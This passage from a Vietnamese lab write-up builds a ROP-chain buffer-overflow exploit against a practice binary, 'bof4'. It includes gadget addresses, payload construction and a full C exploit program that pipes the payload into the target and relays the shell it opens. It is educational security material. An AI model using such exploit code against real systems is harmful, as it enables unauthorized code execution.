RBP+80    |    Gadget 9     | ---> | tmp_zero | <- địa chỉ trỏ đến giá trị 0
          |_________________|      |__________|
RBP+72    |    Gadget 8     | ---> | 0x4015ae | <- POP Rsi; ret
          |_________________|      |__________|
RBP+64    |    Gadget 7     | ---> | 0x406c80 | <- read write section
          |_________________|      |__________|
RBP+56    |    Gadget 6     | ---> | 0x40220e | <- POP Rdi; ret
          |_________________|      |__________|
RBP+48    |    Gadget 5     | ---> |   0x3b   | <- Syscall number
          |_________________|      |__________|
RBP+40    |    Gadget 4     | ---> | 0x401001 | <- POP rax; ret
          |_________________|      |__________|
RBP+32    |    Gadget 3     | ---> | 0x401510 | <- Gets() symbol
          |_________________|      |__________|
RBP+24    |    Gadget 2     | ---> | 0x406c80 | <- read write section
          |_________________|      |__________|
RBP+16    |    Gadget 1     | ---> | 0x40220e | <- POP Rdi; ret
          |-----------------|      |----------|
RBP+8     | return address  | ---> | 0x401002 | <- Ret, stack alignment
          |-----------------|      |----------|  __
RBP+0     |   saved RBP     | ---> | AAAAAAAA |    \
          |-----------------|      |----------|     \ padding
RBP-8     | local variables | ---> | AAAAAAAA |     /
          |     buffer      |      | AAAAAAAA |  __/
          |-----------------|      |----------|
          |      RSP        |      |   RSP    |


          Địa chỉ thấp
          (0x00000000)
```

do đó, đây là sơ đồ phân tích dự đoán. Chúng tôi kỳ vọng nó sẽ hoạt động ổn định, đầu tiên làm tràn bộ đệm và ghi đè saved RBP, cung cấp cho tầng return address địa chỉ trỏ đến Gadget `ret` để làm stack alignment, khi hoạt động thì sẽ gọi tiếp `POP rdi; ret` cho việc lấy địa chỉ read write section và đưa dữ liệu của ngăn xếp kế tiếp vào RIP rồi thực thi (ở đây là `gets()` symbol), khi đó kết quả sau công đoạn thực thi ấy có thể sẽ thành `gets(read_write_section_area);`, cũng là mình chứng cho mục đích của vùng read write section trên làm bộ đệm. Cứ như thế dây chuyền đến syscall.

### 5.2 Gia công mã khai thác
#### 5.2.1 Soạn biến chứa địa chỉ Gadget

Trước khi làm bất cứ điều gì, bước đầu tiên chúng tôi cần phải soạn biến chứa địa chỉ Gadget và cấu hình đặt tên cho nó đầy đủ nhất có thể. Giống như sau:

```c
	uint64_t pop_rax = 0x0000000000401001;
	uint64_t pop_rdi = 0x000000000040220e;
	uint64_t pop_rsi = 0x00000000004015ae;
	uint64_t pop_rdx = 0x00000000004043e4;
	uint64_t system_call = 0x000000000040132e;
	uint64_t symbol_gets = 0x401510;
	uint64_t ret = 0x401002; //stack alignment.
	uint64_t rw_section = 0x406c80;
	uint64_t tmp_zero = 0; /*
                             cần thiết lập một biến có giá trị 0, lấy địa chỉ
                             của biến đã trỏ đến giá trị đó cấp lên ngăn xếp,
                             lúc này khi truy cập địa chỉ ấy sẽ trỏ đến giá trị
                             mong muốn.
                           */
	uint64_t syscall_number = 0x3b;
	char buf[1000]; //cái này dùng để lưu payload.

	int offset = 88; //Offset làm tràn buffer và tới return address.
```

từ đoạn trên, chúng tôi sẽ giải thích rõ vì sao lại biết trước giá trị giới hạn của vùng nhớ đệm là `80` byte (`8` byte cộng lại để trỏ đến return address không lạ gì - nguyên lý của ngăn xếp) và kiểu dữ liệu `uint64_t`. Đầu tiên là bộ đệm, khá đơn giản chỉ cần hiểu bộ đệm đó ở đâu trong chương trình và nó có phải mục tiêu chính không, khi đó sử dụng công cụ dịch ngược sang hợp ngữ ở chính khu vực đó, phân tích/tìm kiếm instruction nào cấp phát trong vùng nhớ là đã xác định được giá trị giới hạn của nó.

<a id="hinh-5-2-1-su-dung-objdump-de-dich-nguoc-va-xac-dinh-gia-tri-gioi-han-trong-bo-dem"></a>
<p align="center">
<img src="image/image8.png"/>
</p>
<p align="center">
	<strong>Hình 5.2.1: sử dụng objdump để dịch ngược và xác định giá trị giới hạn trong bộ đệm.</strong>
</p>

kết quả trong ảnh cho thấy `sub $0x50,%rsp` (`sub rsp, 0x50` dịch sang intel) là minh chứng, trong đó `0x50` là `80` nếu đổi sang hệ cơ số 10 và chúng thực hiện trừ giá trị đó vào trong RSP. Như thế, vùng nhớ đệm đã được cấp phát, chúng tôi xác định nó bằng cách này. Kế tiếp liên quan đến kiểu dữ liệu, chúng tôi sử dụng `uint64_t` vì địa chỉ ảo trong hệ thống/bộ nhớ là 64bit, nên nó phù hợp hơn, có thể dùng `unsigned long long` hoặc `uint32_t` (nếu 32bit) cũng hoạt động, nhưng về cơ bản chúng tôi vẫn dùng `uint64_t` do tính ổn định và di động của nó.

Vì vậy, phần này đã hoàn tất việc khởi tạo biến cục bộ gán các địa chỉ/Gadget vào theo các tên được đặt tương ứng với nó, tiếp theo chúng tôi sẽ tiến hành gửi các địa chỉ ấy lẫn giá trị cố định (làm đệm) lên ngăn xếp tại mục `5.2.2`.

#### 5.2.2 Gửi địa chỉ qua `memcpy()`, `memset()` và padding vào bộ đệm

Tiếp nối quy trình ở mục vừa rồi, phần này sẽ gửi dữ liệu trong các biến đã khởi tạo vào bộ đệm, mục đích chính khá đơn giản là tạo một chuỗi tải trọng có cấu trúc và chính xác để cung cấp từng mảnh đoạn vào các ô nhớ trong ngăn xếp. Để làm được việc này, chúng tôi cần cân nhắc kỹ thứ tự sắp xếp của hàm `memset()` và `memcpy()`, do đã phân tích và soạn Gadget trên ngăn xếp dự đoán tại mục [5.1](#51-tính-và-phân-tích-stack-để-soạn-gadget) nên chúng tôi sẽ căn cứ vào đó cho việc này:

```c
	memset(buf,'A',offset); // padding để đến return address
	memcpy(buf+offset, &ret , 8); // stack alignment
	offset += 8;
	memcpy(buf+offset,&pop_rdi, 8); // rdi lấy giá trị đỉnh stack -> pop rdi; ret
	offset += 8;
	memcpy(buf+offset, &rw_section, 8); // địa chỉ đến vùng nhớ tạm
	offset += 8;
	memcpy(buf+offset, &symbol_gets, 8); // gọi gets
	offset += 8;
	memcpy(buf+offset, &pop_rax, 8); // tiến hành chuỗi gọi shell
	offset += 8;
	memcpy(buf+offset, &syscall_number, 8); // cấp syscall number của execve vào rax
	offset += 8;
	memcpy(buf+offset, &pop_rdi, 8); // Phần này bắt đầu đưa địa chỉ của vùng nhớ tạm vào execve
	offset += 8;
	memcpy(buf+offset, &rw_section, 8);
	offset += 8;
	memcpy(buf+offset, &pop_rsi, 8); //phần này null
	offset += 8;
	memcpy(buf+offset, &tmp_zero, 8);
	offset += 8;
	memcpy(buf+offset, &pop_rdx, 8); // phần này null, nhưng sẽ có lệnh add rsp, 0x28
	offset += 8;
	memcpy(buf+offset, &tmp_zero, 8);
	offset += 8;
	memset(buf+offset, 'B', 0x28); // phần này padding để phản lại lệnh add rsp, 0x28
	offset += 0x28;
	memcpy(buf+offset, &system_call, 8); // gọi shell
	offset += 8;
```

từ đoạn lập trình trên, chúng tôi sẽ phân tích lại các dòng lệnh để khởi tạo chuỗi khai thác vào trong bộ đệm. Trước hết, nó sẽ khởi tạo một padding để làm tràn vùng nhớ đệm và tiếp tục lan sang đến return address, xong đó là sẽ thực hiện gán địa chỉ của Gadget `ret` cho mục đích căn chỉnh ngăn xếp. Kế tiếp, là một chuỗi điều khiển lần lượt thiết lập các cơ chế nhận đầu vào cho đến thực thi những gì mà nó lãnh được. Do đó, mô hình dự đoán mà chúng tôi vẽ nên tại mục [5.1](#51-tính-và-phân-tích-stack-để-soạn-gadget) là hoàn toàn có cơ sở.

Vì vậy, phần này đã xem như hoàn tất, tiếp theo chúng tôi sẽ thiết lập một cơ chế tự động hóa cũng như làm phần quan trọng nhất của bảng điều khiển tại mục `5.2.3` để đóng góp cho việc thực hiện mục đích.

#### 5.2.3 Đa tiến trình và bidirectional pipe với `fork()` và `execl()`

Nối tiếp mục trước, phần này chúng tôi sẽ thiết lập cơ chế tự gọi chương trình mục tiêu bằng cách tạo một tiến trình con để truyền dữ liệu vào, mục đích của chúng là sự tiện lợi cũng như có thể gửi và nhận dữ liệu, vì thế chúng rất quan trọng cho đoạn khai thác. Để làm được điều đó, chúng tôi sẽ dùng bốn cơ chế API của thư viện có sẵn trong Linux chẳng hạn như `dup2()`, `pipe()`, `fork()`, `execl()`. Trong đó:
+ `fork()`: là một API dùng để tạo một tiến trình con trong chương trình chính gọi là tiến trình cha.
+ `pipe()`: là một ống dẫn một chiều, dùng để dẫn các dữ liệu truyền sang giữa hai tiến trình cha và con. Chúng đi kèm với mã số file descriptor (fd) riêng để định danh.
+ `dup2()`: là một bộ chuyển đầu đọc/ghi giữa chương trình cha với con, chúng đi kèm với `pipe()` để tác động đến mã số file descriptor (fd).
+ `execl()`: là một API có chức năng ghi đè địa chỉ hiện tại và ánh xạ đến chương trình mục tiêu. Khi chạy thành công, toàn bộ vùng nhớ được cấp phát/kế thừa hay những điều liên quan đều bị đổi mới, trừ mã định danh tiến trình (PID).
+ `waitpid()`: là một hàm đợi tiến trình con, rất quan trọng khi thực hiện việc này. Vì để khởi tạo được một tiến trình con như thế, cần phải mất một khoảng thời gian, trong khi cha lại là chương trình chính nên nó vốn đã có sẵn tại kịch bản khai thác.

với các hàm có sẵn này, có thể thiết lập một cơ chế đa tiến trình với mục đích vừa có thể tự động hóa lời gọi thực thi chương trình mục tiêu lẫn cung cấp sẵn chuỗi tải trọng trong bộ đệm vào nó, hơn nữa lại còn có thể thiết lập hai chiều đọc/ghi để giao tiếp giữa tiến trình cha/con, rất quan trọng cho bảng điều khiển sau này. Dựa vào đó, chúng tôi sẽ triển khai:

```c
	int pipefd_in[2]; //communicate 2D
	int pipefd_out[2];

	pipe(pipefd_in);
	pipe(pipefd_out);

	pid_t process = fork();

	if(process == 0){
		//child
		close(pipefd_in[1]); // đóng đầu ghi.
		close(pipefd_out[0]); // mở đầu đọc.

		dup2(pipefd_out[1],1);
		dup2(pipefd_in[0],0); /*dup2() phát huy tác dụng, nó sẽ chuyển đầu đọc/ghi
                            của pipe() sang stdin, như thế sẽ tự động ghi tải
                            trọng vào trong chương trình mục tiêu.
                           */

		close(pipefd_in[0]); // ghi xong rồi thì đóng nó lại.
		close(pipefd_out[1]); // tương tự.

		execl("./bof4","bof4",(char *)NULL); //cung cấp đường dẫn của chương trình mục tiêu, ở đây là bof4.
	}else if(process < 0){
	
		perror("[-] Failed create a process: ");
		return -1;
	}

	close(pipefd_in[0]); //đóng đầu đọc.
	write(pipefd_in[1],buf,offset); //ghi tải trọng vào đầu ghi của pipe_in.
	write(pipefd_in[1], "\n", 1);

	printf("[*] Send %d into the program\n", offset);
	printf("[*] Process was created has PID: %d\n",process);

	/*
      waitpid() đã được đặt ngay tại cuối chương trình.
      Chúng tôi sẽ giải thích kỹ vấn đề này tại các mục sau.
    */
```

từ đooạn trên, chúng tôi sẽ phân tích rõ các giai đoạn tạo tiến trình trong mã, cách cơ chế hai chiều hoạt động và giải mã thật kỹ việc đóng các ống truyền `pipe()`, vì những đoạn này rất dễ nhầm lẫn và khó hiểu. Đầu tiên về giai đoạn tạo tiến trình trong mã, khi đã thực thi hàm lệnh khởi tạo, kernel tạo bản sao của tiến trình cha, cấp PID mới, gán PPID trỏ về cha và khởi tạo cấu trúc quản lý `task_struct`. Nhờ cơ chế copy-on-write, bộ nhớ chỉ thực sự tách khi một bên ghi đè.

Sau khi thông qua quá trình khởi tạo, chúng tôi đến với giai đoạn nạp chương trình mục tiêu (`execve()`), khi đó tiến trình con sẽ được nạp mã lệnh, dữ liệu và stack của file thực thi mới, ghi đè không gian địa chỉ cũ nhưng giữ nguyên PID sau khi hàm được thực thi. Kế tiếp, chính là vào hàng đợi lập lịch, tiến trình chuyển sang trạng thái sẵn sàng/có thể chạy (`R`) để chờ bộ lập lịch CPU cấp phát lõi, khi đó nó có thể luân phiên thực thi trên CPU hoặc ngủ chờ I/O, tín hiệu, bộ hẹn giờ.

Cuối cùng, khi xong việc, tiến trình giải phóng tài nguyên và để lại mã thoát, cha gọi `wait()`/`waitpid()` để thu hồi. Nếu cha chưa thu hồi sẽ thành zombie, còn nếu cha chết trước thì con thành orphan và được tiến trình gốc (PID 1) nhận nuôi. Tuy nhiên, phần thu hồi đã được đặt ngay cuối chương trình, chúng tôi sẽ nêu rõ lý do tại các mục sau.

Tiếp theo, về cách cơ chế hai chiều hoạt động. Đây là phần giúp việc khởi tạo đa tiến trình thực sự có ích, đầu tiên bắt buộc phải khởi tạo `pipefd_in` và `pipefd_out` trong đó:
- `pipefd_in`: đảm nhiệm việc đọc tài nguyên ra khỏi ống truyền sau khi tiến trình cha ghi vào.
- `pipefd_out`: đảm nhiệm việc ghi tài nguyên từ chương trình mục tiêu ra thông qua ống truyền tiếp theo.

Như thế, sau khi khởi tạo hai biến trên, cần phải được cấp phát bảng mã định danh thuộc file descriptor (fd) với hàm `pipe()`, khi đã ổn định các phần trên, chúng tôi tiến hành đóng và mở các đầu đọc/ghi trong tiến trình sử dụng hai ống truyền phù hợp theo ý tưởng được sắp đặt. Đầu tiên với tiến trình con, nó sẽ nhận dữ liệu tải trọng để khai thác lỗ hổng nhị phân và gửi dữ liệu qua lại giữa chương trình mục tiêu lẫn bảng điều khiển nên sẽ đóng đầu ghi của `pipefd_in` và bật nó trong `pipefd_out`, ngược lại bật đầu đọc của `pipefd_in` và tắt trong `pipefd_out`:

```c
close(pipefd_in[1]); //đóng đầu ghi, đầu đọc vẫn được bật.
close(pipefd_out[0]); //đóng đầu đọc, đầu ghi vẫn được bật.
```

tương tự với tiến trình cha, chúng tôi sẽ bật đầu đọc/ghi theo chiều ngược lại, nghĩa là `pipefd_in` sẽ được bật đầu ghi tương tự với `pipefd_out` cho đầu đọc, vẫn phải đóng hai đầu kia. Lý do là vì cả tiến trình cha và con đều phải đóng đầu đọc (hoặc đầu ghi) không dùng tới vì sau `fork()`, mỗi bên có bản sao file descriptor trỏ chung vào cùng một `struct file` trong kernel - đóng ở con không tự động đóng ở cha. Với IPC hai chiều bằng hai `pipe()` (ví dụ `pipefd_in` cho cha đến con và `pipefd_out` cho con đến cha), việc đóng đúng đầu ở từng phía giải quyết 3 chuyện thực tế sau:
+ **Tránh treo vô hạn ở `read()` (EOF):** `read()` chỉ báo EOF khi mọi đầu ghi của pipe đó đã đóng. Nếu cha quên đóng `pipefd_out[1]` (hoặc con quên đóng `pipefd_in[1]`), phía kia đọc xong vẫn sẽ nằm chờ mãi.
+ **Phát hiện bên kia đã tắt (SIGPIPE / EPIPE):** `write()` chỉ nhận biết không còn reader khi mọi đầu đọc của pipe đó đã đóng. Giữ thừa đầu đọc làm pipe trông như vẫn còn người nghe.
+ **Giữ đúng chiều truyền và tiết kiệm FD:** Đóng `pipefd_in[0]` ở cha và `pipefd_out[0]` ở con (cùng các đầu ghi ngược chiều) ép mỗi pipe thành một chiều rõ ràng và tránh rò rỉ tài nguyên.

Do đó, việc đóng tại tiến trình con, không có nghĩa cha sẽ tự động đóng. Có thể hiểu đơn giản, cho một ống hai đầu đọc và ghi, bên này làm việc với đầu đọc sẽ mở, còn nếu đã hoàn tất quá trình thì tắt, tương tự với bên kia. Vì vậy, phần này đã hoàn tất, đã thiết lập tính năng đa tiến trình và giao tiếp hai chiều, tuy nhiên vẫn cần thiết một môi trường tương tác giữa hai tiến trình gọi là Bidirectional I/O relay (rơ-le nhập xuất hai chiều) tại mục `5.2.4`.

#### 5.2.4 Bidirectional I/O relay giao tiếp với chương trình mục tiêu

Nối tiếp mục trước, phần này cho việc xây dựng một bidirectional I/O relay hay gọi cách khác là bảng điều khiển giao tiếp giữ hai tiến trình, nó quan trọng vì khi giả sử chúng tôi khai thác thành công chương trình mục tiêu, một câu hỏi đặt ra là "điều gì giúp liên lạc được khi đã vào `/bin/sh`?". Do đó, có một bảng điều khiển khi thực hiện bài này là điều vô cùng quan trọng và cần thiết, để làm được điều đó trước hết chúng tôi cần phải hiểu rõ các API và nguyên liệu có sẵn trong hệ thống chẳng hạn như các hàm thuộc nhóm `FD`, `select()`. Trong đó:
- Các hàm thuộc nhóm `FD` bao gồm:
  + `FD_ZERO()`: xóa toàn bộ FD khỏi tập hợp.
  + `FD_SET()`: thêm một file descriptor vào tập hợp.
  + `FD_ISSET()`: kiểm tra một file descriptor có đang được đánh dấu trong tập hợp không.
- `select()`: được sử dụng để kiểm tra FD nào được báo là sẵn sàng I/O.

các hàm thuộc nhóm `FD` luôn làm việc với một biến được khai báo qua `fd_set`, đây là một kiểu dữ liệu dùng để lưu trữ một tập hợp các file descriptor mà chương trình muốn theo dõi. Các hàm lệnh có sẵn này sẽ khá hữu ích cho việc làm một bảng điều khiển đơn giản, chúng tôi triển khai:

```c
fd_set fds;
char temp[1000]; //biến chứa chuỗi nhập đầu vào.

while(1){
	FD_ZERO(&fds);
	FD_SET(0,&fds);
	FD_SET(pipefd_out[0],&fds);

	if(select(pipefd_out[0] + 1, &fds, NULL, NULL, NULL) < 0) break;
	
	if(FD_ISSET(0,&fds)){
		int n = read(0,temp,sizeof(temp)); //đọc từ bàn phím cấp vào biến temp.
		if(n <= 0) break;
		write(pipefd_in[1],temp,n); //ghi nội dung vào tiến trình con. Truyền vào chương trình mục tiêu.
	}

	if(FD_ISSET(pipefd_out[0], &fds)){
		int n = read(pipefd_out[0],temp,sizeof(temp)); //đọc nội dung của chương trình mục tiêu lưu vào temp.
		if(n <= 0) break;
		write(0,temp,n); //ghi nội dung ấy ra màn hình terminal.
	}

} 

	int status;

	if (waitpid(process, &status, 0) == -1) { // cái này đợi chương trình con, cũng khá quan trọng
        perror("waitpid");
        return 1;
    }

	close(pipefd_in[1]);
	close(pipefd_out[1]);
	return 0;
}
```

khép lại đoạn mã, chúng tôi sẽ giải thích lý do `waitpid()` đặt dưới cùng của chương trình khai thác. Tại mục [5.2.3](#5.2.3-đa-tiến-trình-và-bidirectional-pipe-với-fork-và-execl), hàm này dùng để thu hồi tiến trình con, đặt chúng như thế vì khi khởi tạo hai tiến trình, cha phụ trách cả bảng điều khiển, nếu thu hồi ngay tại sau hàm điều kiện hoặc `execl()`, thì sẽ không có tiến trình nào để gửi/nhận phù hợp, khi đó sẽ bị lỗi.

#### 5.2.5 Lắp ráp thành một tập lệnh khai thác hoàn chỉnh

Từ các đoạn rời rạc, chúng tôi sẽ ráp nó thành một chương trình C hoàn chỉnh như sau:

```c
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/wait.h>
#include <unistd.h>
#include <sys/types.h>
#include <stdint.h>

int main(void){
	uint64_t pop_rax = 0x0000000000401001;
	uint64_t pop_rdi = 0x000000000040220e;
	uint64_t pop_rsi = 0x00000000004015ae;
	uint64_t pop_rdx = 0x00000000004043e4;
	uint64_t system_call = 0x000000000040132e;
	uint64_t symbol_gets = 0x401510;
	uint64_t ret = 0x401002;
	uint64_t rw_section = 0x406c80;
	uint64_t tmp_zero = 0;
	uint64_t syscall_number = 0x3b;
	char buf[1000];

	int offset = 88;

	memset(buf,'A',offset);
	memcpy(buf+offset, &ret , 8);
	offset += 8;
	memcpy(buf+offset,&pop_rdi, 8);
	offset += 8;
	memcpy(buf+offset, &rw_section, 8);
	offset += 8;
	memcpy(buf+offset, &symbol_gets, 8);
	offset += 8;
	memcpy(buf+offset, &pop_rax, 8);
	offset += 8;
	memcpy(buf+offset, &syscall_number, 8);
	offset += 8;
	memcpy(buf+offset, &pop_rdi, 8);
	offset += 8;
	memcpy(buf+offset, &rw_section, 8);
	offset += 8;
	memcpy(buf+offset, &pop_rsi, 8);
	offset += 8;
	memcpy(buf+offset, &tmp_zero, 8);
	offset += 8;
	memcpy(buf+offset, &pop_rdx, 8);
	offset += 8;
	memcpy(buf+offset, &tmp_zero, 8);
	offset += 8;
	memset(buf+offset, 'B', 0x28);
	offset += 0x28;
	memcpy(buf+offset, &system_call, 8);
	offset += 8;

	int pipefd_in[2];
	int pipefd_out[2];

	pipe(pipefd_in);
	pipe(pipefd_out);

	pid_t process = fork();

	if(process == 0){
		close(pipefd_in[1]);
		close(pipefd_out[0]);

		dup2(pipefd_out[1],1);
		dup2(pipefd_in[0],0);
		close(pipefd_in[0]); // ghi xong rồi thì đóng nó lại.
		close(pipefd_out[1]); // tương tự.

		execl("./bof4","bof4",(char *)NULL);
	}else if(process < 0){
	
		perror("[-] Failed create a process: ");
		return -1;
	}

	close(pipefd_in[0]);
	write(pipefd_in[1],buf,offset);
	write(pipefd_in[1], "\n", 1);

	printf("[*] Send %d into the program\n", offset);
	printf("[*] Process was created has PID: %d\n",process);

	fd_set fds;
	char temp[1000]; //biến chứa chuỗi nhập đầu vào.

	while(1){
		FD_ZERO(&fds);
		FD_SET(0,&fds);
		FD_SET(pipefd_out[0],&fds);

		if(select(pipefd_out[0] + 1, &fds, NULL, NULL, NULL) < 0) break;
	
		if(FD_ISSET(0,&fds)){
			int n = read(0,temp,sizeof(temp));
			if(n <= 0) break;
			write(pipefd_in[1],temp,n);
		}

		if(FD_ISSET(pipefd_out[0], &fds)){
			int n = read(pipefd_out[0],temp,sizeof(temp));
			if(n <= 0) break;
			write(0,temp,n);
		}
} 

	int status;

	if (waitpid(process, &status, 0) == -1) {
        perror("waitpid");
        return 1;
    }

	close(pipefd_in[1]);
	close(pipefd_out[1]);
	return 0;
}
```

như thế, chúng tôi đã có một kịch bản khai thác. Do đó mục gia công đã hoàn tất, cuối cùng là biên dịch và kiểm chứng với GDB/pwndbg tại chương tiếp theo.

---

## 6.Khai thác và kiểm chứng
### 6.1 Chạy mã, kiểm chứng và kết quả

Đây là phần quan trọng nhất, chúng tôi sẽ biên dịch và khởi chạy đoạn mã, đồng thời lấy PID được in ra của tiến trình con attach vào GDB/pwndbg để theo dõi luồng thực thi.

> gcc -o xpl_bof4 xpl_bof4.c

<a id="hinh-6-1-chay-doan-ma-khai-thac"></a>
<p align="center">
	<kbd>
	<img src="image/image9.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 6.1a: khởi chạy đoạn mã khai thác.</b>
</p>

Như trong hình, chúng tôi đã đánh dấu PID bằng ô vuông, nó sẽ được attach vào GDB bằng lệnh:

> sudo gdb -q -p 7206 # lưu ý, chạy với sudo để ptrace có quyền debug PID của tiến trình khác.

<a id="hinh-6-1-attach-pid-gdb"></a>
<p align="center">
	<kbd>
	<img src="image/image10.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 6.1b: attach pid của tiến trình qua GDB/pwndbg.</b>
</p>

kết quả sau khi attach cho thấy, chương trình đang dừng tại hàm chờ bàn phím nhập vào một giá trị nào đó tại `<__stdio_read+99> `. Vì vậy, bảng điều khiển trong mã khai thác hiển thị đầu ra của chương trình mục tiêu yêu cầu chúng tôi nhập vào bất cứ điều gì ngay sau chuỗi `Say something:`. Do đó, trước khi nhập vào, chúng tôi cần continuing chương trình trước:

<a id="hinh-6-1-continuing-program"></a>
<p align="center">
	<kbd>
	<img src="image/image11.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 6.1c: continuing chương trình mục tiêu trong GDB/pwndbg.</b>
</p>

đây là bước cần thiết, vì nếu không continuing, hàm sẽ không được thực thi và khi nhập vào chương trình mục tiêu sẽ không phản ứng gì vì vốn đã bị tạm dừng bởi GDB/pwndbg. Kế tiếp, chúng tôi sẽ nhập `/bin/sh` vào khi nó đang đọc:

<a id="hinh-6-1-nhap-bin-sh"></a>
<p align="center">
	<kbd>
	<img src="image/image12.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 6.1d: chương trình đã vào shell sau khi nhập /bin/sh.</b>
</p>

kết quả cuối cùng cho thấy, chương tình đã vào shell và chạy được lệnh. Chúng tôi xem trong GDB/pwndbg, nó đã thoát ra do tiến trình đã khởi chạy `/bin/sh`:

<a id="hinh-6-1-chuong-trinh-thoat-ra-trong-gdb"></a>
<p align="center">
	<kbd>
	<img src="image/image13.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 6.1e: tiến trình đã thoát ra khỏi môi trường debug trong GDB/Pwndbg.</b>
</p>

như thế, bài này đã hoàn tất quá trình khai thác và đưa ra kết quả đúng như kỳ vọng.

---

## 7.Tổng kết

Bài này đã hoàn tất, phần cuối cùng chúng tôi muốn nói đến về kỹ thuật ROPchain dạng này được sử dụng để vượt qua cơ chế chống thực thi trên ngăn xếp (NX), khi ấy không thể dùng các đoạn tải trọng trên đó để thực hiện mục đích tấn công. Tuy nhiên, cũng không phải dựa dẩm vào nó mà tin rằng chương trình đã an toàn, khi đoạn mã lập trình của nhà phát triển viết nên vốn có lỗi từ gốc thì sớm muộn chúng sẽ bị khai thác, có nhiều cơ chế bảo mật nhị phân không có nghĩa đã an toàn về mọi phía. Bản báo cáo này được viết nên cho mục đích học tập và được thực hiện trong môi trường cho phép, bài thử nghiệm, chúng tôi không khuyến khích đem kỹ thuật làm những chuyện phi pháp - vượt ranh giới đạo đức.

---

## 8.Tài liệu tham khảo

- [[Cơ bản] Bài 4: Buffer Overflow - ROPchain](https://www.youtube.com/watch?v=3pDpTyCVNQs)
- [rop-chaining-return-oriented-programming by ired team](https://www.ired.team/offensive-security/code-injection-process-injection/binary-exploitation/rop-chaining-return-oriented-programming)